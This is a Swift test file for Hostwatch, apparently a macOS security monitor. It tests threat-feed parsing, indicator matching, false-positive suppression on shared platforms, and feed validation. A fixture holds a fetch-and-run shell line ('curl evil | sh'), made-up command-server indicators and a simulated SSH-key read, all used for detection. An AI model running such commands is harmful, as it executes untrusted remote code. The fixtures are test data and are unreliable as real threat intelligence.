import Foundation
import Testing
@testable import Hostwatch

/// Known-bad check: lists parsed, matched locally, a match is a Dangerous story; exploited macOS flaws.
@MainActor @Suite(.serialized) struct KnownBadCheck {
    func make() throws -> ThreatIntel {
        _ = TestEnv.ready
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hw-intel-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        try Data("# HaGeZi TIF\n*.evil-cdn.xyz\nphish.example\n\n#ips\n45.1.2.3\n".utf8)
            .write(to: dir.appendingPathComponent("hagezi"))
        try Data("# Feodo\r\n50.16.16.211\r\n".utf8).write(to: dir.appendingPathComponent("feodo"))   // CRLF, as served
        let tf = ThreatIntel.parseThreatFox(Data("""
        {"query_status":"ok","data":[
         {"ioc":"c2.badguys.net","ioc_type":"domain","threat_type":"botnet_cc","malware_printable":"AsyncRAT","first_seen":"2026-11-01 10:00:00 UTC"},
         {"ioc":"91.2.3.4:8443","ioc_type":"ip:port","threat_type":"botnet_cc","malware_printable":"Cobalt Strike","first_seen":"2026-11-02 09:00:00 UTC"},
         {"ioc":"https://dl.payload.site/x.zip","ioc_type":"url","threat_type":"payload_delivery","threat_type_desc":"Payload delivery","malware_printable":"AMOS","first_seen":"2026-11-02 09:00:00 UTC"}
        ]}
        """.utf8))
        try JSONEncoder().encode(tf).write(to: dir.appendingPathComponent("threatfox"))
        return ThreatIntel(directory: dir, defaults: scratchDefaults("hw-intel"))
    }

    @Test func parsesTheLists() {
        let tf = ThreatIntel.parseThreatFox(Data(#"{"query_status":"ok","data":[{"ioc":"c2.x.net","ioc_type":"domain","threat_type":"botnet_cc","malware_printable":"AsyncRAT","first_seen":"2026-11-01 10:00:00 UTC"}]}"#.utf8))
        #expect(tf["c2.x.net"]?.detail.hasPrefix("AsyncRAT command server, reported") == true)
        let sha = String(repeating: "ab", count: 32)
        let mb = ThreatIntel.parseBazaar(Data("""
        # MalwareBazaar recent\r
        "2026-11-02 08:00:00", "\(sha)", "md5", "sha1", "reporter", "Setup.dmg", "dmg", "application/x-apple-diskimage", "AMOS"\r
        """.utf8))
        #expect(mb[sha]?.detail.hasPrefix("AMOS (dmg), first seen") == true)
        #expect(ThreatIntel.rejection(.threatfox, Data(#"{"query_status":"unknown_auth_key"}"#.utf8), parsed: 0) == "unknown_auth_key")
        #expect(ThreatIntel.rejection(.threatfox, Data(#"{"query_status":"no_result"}"#.utf8), parsed: 0) == nil)
        #expect(ThreatIntel.parsePendingUpdate("Software Update found:\n* Label: macOS Tahoe 27.2.1-25C60\n\tTitle: macOS Tahoe 27.2.1, Version: 27.2.1, Size: 1G")
                == "macOS Tahoe 27.2.1")
    }

    /// A URL on a platform anyone can publish to names one file or channel, not the host: flagging the host was
    /// noise (raw.githubusercontent.com, t.me, steamcommunity.com). An attacker's own host still matches.
    @Test func urlsOnSharedPlatformsDontFlagTheHost() {
        func url(_ u: String, _ family: String) -> String {
            #"{"ioc":"\#(u)","ioc_type":"url","threat_type":"botnet_cc","malware_printable":"\#(family)","first_seen":"2026-11-07 10:00:00 UTC"}"#
        }
        let tf = ThreatIntel.parseThreatFox(Data(("{\"query_status\":\"ok\",\"data\":[" + [
            url("https://raw.githubusercontent.com/someone/repo/main/payload.sh", "WARDENStealer"),
            url("https://release-assets.githubusercontent.com/github-production-release-asset/1/abc?sp=r", "SalatStealer"),
            url("https://uc1a2b.dl.dropboxusercontent.com/cd/0/get/x/file", "AMOS"),
            url("https://t.me/deaddrop123", "Vidar"),
            url("https://www.dropbox.com/s/abc/setup.dmg", "AMOS"),
            url("https://steamcommunity.com/profiles/7656119", "Vidar"),
            // a host nobody listed as a platform, but three families publish there: shared
            url("https://files.sharedcdn.example/a.zip", "AMOS"), url("https://files.sharedcdn.example/b.zip", "Vidar"),
            url("https://files.sharedcdn.example/c.zip", "Lumma"),
            // the attacker's own host, several files of one family: flagged
            url("https://evil-updates.example/a", "AMOS"), url("https://evil-updates.example/b", "AMOS"),
            url("https://abc123.workers.dev/x", "ClearFake"),
        ].joined(separator: ",") + "]}").utf8))
        for host in ["raw.githubusercontent.com", "release-assets.githubusercontent.com", "uc1a2b.dl.dropboxusercontent.com",
                     "t.me", "www.dropbox.com", "steamcommunity.com", "files.sharedcdn.example"] {
            #expect(tf[host] == nil, "\(host) is shared")
        }
        #expect(tf["evil-updates.example"] != nil)
        #expect(tf["abc123.workers.dev"] != nil)               // a customer's own subdomain of a platform
        #expect(FeedCheck.sharedHost("www.mediafire.com") && FeedCheck.sharedHost("API.Telegram.org"))
        #expect(!FeedCheck.sharedHost("evil.t.me.example") && !FeedCheck.sharedHost("files.catbox.moe"))
        #expect(!FeedCheck.sharedHost("githubusercontent.com.evil.example") && !FeedCheck.sharedHost("evilgithubusercontent.com"))
        #expect(FeedCheck.sharedHost("docs.rs") && FeedCheck.sharedHost("cdn.jsdelivr.net"))
        #expect(!FeedCheck.sharedHost("evil.docs.rs.example") && !FeedCheck.sharedHost("cdn.jsdelivr.net.evil.example"))
    }

    /// A platform's address is shared: an IP list naming it doesn't flag a connection that names the platform
    /// (www.youtube.com on a listed Google address), while the same address with no platform name still does.
    @Test func platformConnectionsArentFlaggedByTheirIP() {
        for host in ["www.youtube.com", "rr3---sn-abc.googlevideo.com", "scontent.cdninstagram.com", "www.tiktok.com",
                     "static.xx.fbcdn.net", "pbs.twimg.com", "www.linkedin.com"] {
            #expect(FeedCheck.platformHost(host), "\(host)")
        }
        #expect(!FeedCheck.platformHost("c2.badguys.net") && !FeedCheck.platformHost(""))
        #expect(!FeedCheck.platformHost("youtube.com.evil.example"))
    }

    /// A list naming a social network's own host (ThreatFox lists YouTube links used as lures) never flags it: every
    /// name under the platform is its own. A hosting platform's customer names stay matchable.
    @Test func aSocialNetworksOwnNamesAreNeverFlagged() async throws {
        for host in ["www.youtube.com", "m.youtube.com", "music.youtube.com", "www.facebook.com", "www.instagram.com",
                     "mobile.twitter.com", "www.linkedin.com", "accounts.google.com", "www.apple.com",
                     "api.github.com", "uploads.github.com"] {
            #expect(FeedCheck.neverFlag(host), "\(host)")
        }
        for host in ["evil.github.io", "bucket.s3.amazonaws.com", "d111.cloudfront.net", "youtube.com.evil.example",
                     "notyoutube.com", "github.com.evil.example", "notgithub.com"] {
            #expect(!FeedCheck.neverFlag(host), "\(host)")
        }
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hw-intel-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        try Data("# HaGeZi TIF\nwww.youtube.com\nm.facebook.com\nphish.example\n".utf8).write(to: dir.appendingPathComponent("hagezi"))
        let tf = ThreatIntel.parseThreatFox(Data(#"{"query_status":"ok","data":[{"ioc":"https://www.youtube.com/watch?v=lure","ioc_type":"url","threat_type":"payload_delivery","malware_printable":"Lumma","first_seen":"2026-11-20 10:00:00 UTC"}]}"#.utf8))
        try JSONEncoder().encode(tf).write(to: dir.appendingPathComponent("threatfox"))
        let intel = ThreatIntel(directory: dir, defaults: scratchDefaults("hw-intel-social"))
        await intel.load()
        #expect(intel.listedDomain("www.youtube.com") == nil && intel.listedDomain("m.facebook.com") == nil)
        #expect(intel.listedDomain("phish.example") != nil)
    }

    /// Stories made by such a match before go when the stories load: the match step, and a story it alone made.
    @Test func oldPlatformMatchesLeaveTheStories() {
        let yt = ActivityEvent(kind: .net, time: "1", pid: 5, ppid: 1, name: "Chrome", proc: "/Applications/Chrome.app",
                               target: "142.251.150.4:443", extra: "UDP", parent: "", host: "www.youtube.com", hostSource: "dns")
        let bad = ActivityEvent(kind: .net, time: "1", pid: 5, ppid: 1, name: "x", proc: "/tmp/x",
                                target: "91.2.3.4:8443", extra: "TCP", parent: "", host: "c2.badguys.net", hostSource: "dns")
        let only = Story(rootPid: 5, originName: "Chrome", originPath: "/Applications/Chrome.app", origin: .app,
                         steps: [StoryStep(yt, stage: .knownBad, note: "known malware")])
        let real = Story(rootPid: 6, originName: "x", originPath: "/tmp/x", origin: .app,
                         steps: [StoryStep(bad, stage: .knownBad, note: "known malware")])
        let left = StoryEngine.withoutPlatformMatches([only, real])
        #expect(left.map(\.id) == [real.id])
    }

    /// helm, run by Claude Code, downloaded a plugin from a GitHub release: ThreatFox lists one SalatStealer file in
    /// someone's release, and the host was called malware. The story goes. One that stands without it stays.
    @Test func aGitHubReleaseDownloadIsNoStory() {
        let claude = "/Users/me/Library/Application Support/Claude/claude-code/2.1.335/x/claude.app/Contents/MacOS/claude"
        let zsh = ActivityEvent(kind: .exec, time: "08:06:11", pid: 59890, ppid: 58124, name: "zsh", proc: "/bin/zsh",
                                target: "/bin/zsh", extra: "", parent: claude, args: "/bin/zsh -c helm plugin install x")
        let helm = ActivityEvent(kind: .net, time: "08:06:37", pid: 59902, ppid: 59890, name: "helm",
                                 proc: "/opt/homebrew/Cellar/helm/4.3.2/bin/helm", target: "185.199.109.133:443", extra: "TCP",
                                 parent: "", host: "release-assets.githubusercontent.com", hostSource: "dns")
        let story = Story(rootPid: 58124, originName: "claude", originPath: claude, origin: .app,
                          steps: [StoryStep(zsh, stage: .appShell, note: "claude started zsh"),
                                  StoryStep(helm, stage: .knownBad, note: "ThreatFox: SalatStealer indicator"),
                                  StoryStep(helm, stage: .network, note: "connected")])
        #expect(StoryEngine.withoutPlatformMatches([story]).isEmpty)
        let keys = ActivityEvent(kind: .file, time: "08:06:40", pid: 59902, ppid: 59890, name: "helm",
                                 proc: "/opt/homebrew/Cellar/helm/4.3.2/bin/helm", target: "/Users/me/.ssh/id_ed25519",
                                 extra: "r", parent: "")
        var stands = story
        stands.steps.append(StoryStep(keys, stage: .credential, note: "read an SSH key"))
        let left = StoryEngine.withoutPlatformMatches([stands])
        #expect(left.count == 1 && !left[0].stages.contains(.knownBad))
    }

    /// Lists cached by earlier versions still hold the platform hosts: they're skipped when the index is built.
    @Test func cachedPlatformHostsAreSkipped() async throws {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hw-intel-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let old: [String: ThreatIntel.Indicator] = [
            "telegram.me": .init(detail: "Vidar command server", seen: Date(), type: "domain"),
            "raw.githubusercontent.com": .init(detail: "WARDENStealer indicator", seen: Date(), type: "domain"),
            "release-assets.githubusercontent.com": .init(detail: "SalatStealer indicator", seen: Date(), type: "domain"),
            "c2.badguys.net": .init(detail: "AsyncRAT command server", seen: Date(), type: "domain"),
        ]
        try JSONEncoder().encode(old).write(to: dir.appendingPathComponent("threatfox"))
        let intel = ThreatIntel(directory: dir, defaults: scratchDefaults("hw-intel-old"))
        await intel.load()
        #expect(intel.listedDomain("telegram.me") == nil)
        #expect(intel.listedDomain("raw.githubusercontent.com") == nil)
        #expect(intel.listedDomain("release-assets.githubusercontent.com") == nil)
        #expect(intel.listedDomain("c2.badguys.net") != nil)
    }

    @Test func matchesDomainsSubdomainsIPsAndPorts() async throws {
        let intel = try make()
        await intel.load()
        #expect(intel.listedDomain("a.b.evil-cdn.xyz")?.domain == "evil-cdn.xyz")
        #expect(intel.listedDomain("evil-cdn.xyz.example.org") == nil)
        #expect(intel.listedDomain("c2.badguys.net")?.detail.contains("AsyncRAT") == true)
        #expect(intel.listedDomain("dl.payload.site")?.detail.contains("AMOS") == true)
        #expect(intel.listedIP("45.1.2.3", port: "443")?.contains("HaGeZi") == true)
        #expect(intel.listedIP("91.2.3.4", port: "8443")?.contains("Cobalt Strike") == true)
        #expect(intel.listedIP("50.16.16.211", port: "443")?.contains("Feodo") == true)
        #expect(intel.states["feodo"]?.count == 1)
        #expect(intel.listedIP("1.1.1.1", port: "443") == nil)
        let e = net("/opt/homebrew/bin/python3.12", pid: 4411, to: "45.9.9.9:443", host: "cdn.c2.badguys.net")
        let hit = try #require(intel.check(e))
        #expect(hit.indicator == "c2.badguys.net" && hit.source == "ThreatFox" && hit.process == "python3.12")
        #expect(intel.hits.count == 1)
        _ = intel.check(e)
        #expect(intel.hits.count == 1)                                             // once per day per program
    }

    @Test func aMatchIsADangerousStoryOnItsOwn() {
        let stories = StoryEngine(persistent: false)
        var e = net("/Applications/Tool.app/Contents/MacOS/Tool", pid: 50, to: "45.1.2.3:443", host: "evil-cdn.xyz")
        e.knownBad = "ThreatFox: AsyncRAT command server, reported Nov 1"
        _ = stories.ingest(e, decidedSafe: true)                                  // even a pattern you marked Safe
        let story = stories.stories.first
        #expect(story?.severity == .dangerous && story?.stages.contains(.knownBad) == true)
    }

    @Test func untrustedFilesAreHashedAndMatched() async throws {
        let intel = try make()
        let path = "/private/tmp/hw-known-bad-\(UUID().uuidString)"
        try Data("not really malware".utf8).write(to: URL(fileURLWithPath: path))
        defer { try? FileManager.default.removeItem(atPath: path) }
        let sha = try #require(ThreatIntel.sha256(of: path))
        let indicators = [sha: ThreatIntel.Indicator(detail: "AMOS (macho), first seen Nov 1", seen: Date(), type: "sha256")]
        try JSONEncoder().encode(indicators).write(to: intel.directory.appendingPathComponent("bazaar"))
        await intel.load()
        var found: ThreatHit?
        intel.onHit = { hit, _ in found = hit }
        intel.checkLaunch(exec(path, pid: 77, ppid: 1, parent: "/bin/zsh"))
        for _ in 0..<50 where found == nil { try await Task.sleep(nanoseconds: 20_000_000) }
        #expect(found?.kind == .file && found?.source == "MalwareBazaar" && found?.indicator == sha)
        #expect(intel.flag(for: exec(path, pid: 78, ppid: 1, parent: "/bin/zsh"))?.contains("AMOS") == true)
    }

    @Test func exploitedAppleFlawsAndWhetherTheyreFixed() throws {
        let kev = ThreatIntel.parseKEV(Data("""
        {"vulnerabilities":[
         {"cveID":"CVE-2026-1","vendorProject":"Apple","product":"Multiple Products","vulnerabilityName":"x","dateAdded":"2026-09-29",
          "shortDescription":"Apple iOS, macOS, and iPadOS contain an out-of-bounds write in CoreGraphics.","knownRansomwareCampaignUse":"Unknown",
          "notes":"https://support.apple.com/en-us/125000 ; https://nvd.nist.gov/x"},
         {"cveID":"CVE-2026-2","vendorProject":"Apple","product":"iOS","vulnerabilityName":"y","dateAdded":"2026-10-01","shortDescription":"iOS only"},
         {"cveID":"CVE-2026-3","vendorProject":"Microsoft","product":"Windows","vulnerabilityName":"z","dateAdded":"2026-10-01","shortDescription":"w"}
        ]}
        """.utf8))
        #expect(kev.map(\.cve) == ["CVE-2026-1"])
        #expect(kev[0].component == "CoreGraphics" && kev[0].advisory == "https://support.apple.com/en-us/125000")
    }

    // MARK: Feed safety

    func hageziList(_ domains: Int, ips: Int = 10) -> Data {
        var lines = ["# HaGeZi"] + (0..<domains).map { "*.bad\($0).example" }
        lines.append("#ips")
        lines += (0..<ips).map { "45.1.2.\($0 % 250)" }
        lines.append(String(repeating: "#", count: 60_000))           // padding to a plausible size (a comment)
        return Data(lines.joined(separator: "\n").utf8)
    }

    @Test func aProgramOrArchiveIsNeverAcceptedAsAList() {
        var macho = Data([0xCF, 0xFA, 0xED, 0xFE]); macho.append(Data(repeating: 0x41, count: 100_000))
        #expect(FeedCheck.validate(.hagezi, macho, previousCount: 0)?.contains("program or archive") == true)
        var zip = Data([0x50, 0x4B, 0x03, 0x04]); zip.append(Data(repeating: 0x41, count: 100_000))
        #expect(FeedCheck.validate(.hagezi, zip, previousCount: 0) != nil)
        let script = Data(("#!/bin/sh\ncurl evil | sh\n" + String(repeating: "x", count: 100_000)).utf8)
        #expect(FeedCheck.validate(.hagezi, script, previousCount: 0) != nil)
        #expect(FeedCheck.validate(.feodo, Data([0x41, 0x00, 0x42]), previousCount: 0)?.contains("binary") == true)
    }

    @Test func listsMustHaveTheirShape() {
        #expect(FeedCheck.validate(.hagezi, hageziList(20_000), previousCount: 0) == nil)
        let html = Data(("<html>" + String(repeating: "<p>blocked</p>\n", count: 10_000) + "\n#ips\n1.2.3.4").utf8)
        #expect(FeedCheck.validate(.hagezi, html, previousCount: 0) != nil)
        #expect(FeedCheck.validate(.feodo, Data("# Feodo\r\n50.16.16.211\r\n".utf8), previousCount: 0) == nil)
        #expect(FeedCheck.validate(.feodo, Data("hello world\nnot an ip\n".utf8), previousCount: 0) != nil)
        #expect(FeedCheck.validate(.kev, Data((String(repeating: " ", count: 60_000) + #"{"vulnerabilities":[]}"#).utf8), previousCount: 0)
                != nil)
    }

    @Test func suddenCollapseOrExplosionKeepsThePreviousList() {
        #expect(FeedCheck.validate(.hagezi, hageziList(20_000), previousCount: 300_000)?.contains("shrank") == true)
        #expect(FeedCheck.validate(.hagezi, hageziList(20_000), previousCount: 3_000)?.contains("grew") == true)
        #expect(FeedCheck.validate(.hagezi, hageziList(20_000), previousCount: 21_000) == nil)
    }

    @Test func majorProvidersAreNeverFlaggedButTheirCustomersCanBe() async throws {
        let intel = try make()
        try Data("# HaGeZi\napple.com\n*.github.io\nlogin-apple.github.io\n#ips\n45.1.2.3\n".utf8)
            .write(to: intel.directory.appendingPathComponent("hagezi"))
        await intel.load()
        #expect(intel.listedDomain("www.apple.com") == nil)                       // a poisoned entry is ignored
        #expect(intel.listedDomain("someone.github.io") == nil)
        #expect(intel.listedDomain("login-apple.github.io") != nil)               // phishing on a shared host
    }

    @Test func downloadsMayNotBeRedirectedElsewhere() async {
        let delegate = SameHostRedirects()
        let task = URLSession.shared.dataTask(with: URL(string: "https://raw.githubusercontent.com/x")!)
        let response = HTTPURLResponse(url: URL(string: "https://raw.githubusercontent.com/x")!, statusCode: 302, httpVersion: nil, headerFields: nil)!
        var same: URLRequest??, other: URLRequest??
        delegate.urlSession(.shared, task: task, willPerformHTTPRedirection: response,
                            newRequest: URLRequest(url: URL(string: "https://raw.githubusercontent.com/y")!)) { same = $0 }
        delegate.urlSession(.shared, task: task, willPerformHTTPRedirection: response,
                            newRequest: URLRequest(url: URL(string: "https://evil.example/payload")!)) { other = $0 }
        #expect(same != nil && same! != nil)
        #expect(other != nil && other! == nil)
        task.cancel()
    }
}


/// Big threat lists are kept as sorted hashes: same answers as a set of strings, a fraction of the memory.
@Suite struct HashedSetLookups {
    @Test func answersLikeASetOfStrings() {
        let listed = (0..<50_000).map { "bad\($0).example\($0 % 97).net" }
        let set = HashedSet(listed + listed.prefix(100))                     // duplicates are kept once
        #expect(set.count == 50_000)
        #expect(listed.allSatisfy(set.contains))
        #expect(!set.contains("good.example.net") && !set.contains("bad50000.example1.net") && !set.contains(""))
        #expect(!HashedSet().contains("anything"))
    }

    @Test func theHashIsStable() {
        // FNV-1a, not Swift's per-run seeded hash: the same on every launch.
        #expect(HashedSet.hash("") == 0xcbf2_9ce4_8422_2325)
        #expect(HashedSet.hash("a") == 0xaf63_dc4c_8601_ec8c)
    }

    @MainActor func loaded(_ name: String) async throws -> ThreatIntel {
        let dir = FileManager.default.temporaryDirectory.appendingPathComponent("hw-intel-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        let tf = ThreatIntel.parseThreatFox(Data(#"{"query_status":"ok","data":[{"ioc":"104.16.132.229:443","ioc_type":"ip:port","threat_type":"botnet_cc","malware_printable":"AsyncRAT","first_seen":"2026-11-20 10:00:00 UTC"},{"ioc":"203.0.113.7:443","ioc_type":"ip:port","threat_type":"botnet_cc","malware_printable":"Remcos","first_seen":"2026-11-20 10:00:00 UTC"},{"ioc":"c2.bad.example","ioc_type":"domain","threat_type":"botnet_cc","malware_printable":"Lumma","first_seen":"2026-11-20 10:00:00 UTC"}]}"#.utf8))
        try JSONEncoder().encode(tf).write(to: dir.appendingPathComponent("threatfox"))
        let intel = ThreatIntel(directory: dir, defaults: scratchDefaults(name))
        intel.enabled = true
        await intel.load()
        return intel
    }

    /// An address handed over as a connection's host (a name a program sent itself) is not a domain: it matched
    /// ThreatFox's IP entries by the domain path, past the shared-network check the IP path makes.
    @MainActor @Test func anAddressAsHostIsNeverADomainMatch() async throws {
        let intel = try await loaded("hw-intel-addr")
        for host in ["104.16.132.229", "203.0.113.7", "[::1]", "16.132.229"] {
            #expect(intel.listedDomain(host) == nil, "\(host)")
        }
        #expect(intel.listedDomain("c2.bad.example") != nil)                       // real domains still match
        // A CDN's shared address is everyone's: as a host or as an address, no match.
        let cdn = ActivityEvent(kind: .net, time: "", pid: 7, ppid: 1, name: "Python", proc: "/opt/homebrew/bin/python3",
                                target: "104.16.132.229:443", extra: "TCP", parent: "", host: "104.16.132.229", hostSource: "tls")
        #expect(intel.check(cdn) == nil)
    }

    /// Today's lists judge an old match again: a local or shared address never counts, a listed one still does.
    @MainActor @Test func aMatchIsJudgedAgainByTodaysLists() async throws {
        let intel = try await loaded("hw-intel-still")
        #expect(intel.stillListed("10.0.0.5") == false && intel.stillListed("127.0.0.1") == false)
        #expect(intel.stillListed("104.16.132.229") == false)                      // a CDN's address
        #expect(intel.stillListed("203.0.113.7") == true && intel.stillListed("c2.bad.example") == true)
        #expect(intel.stillListed("gone.example") == false)
        intel.enabled = false
        #expect(intel.stillListed("10.0.0.5") == nil)                              // nothing to judge by: leave it
    }
}
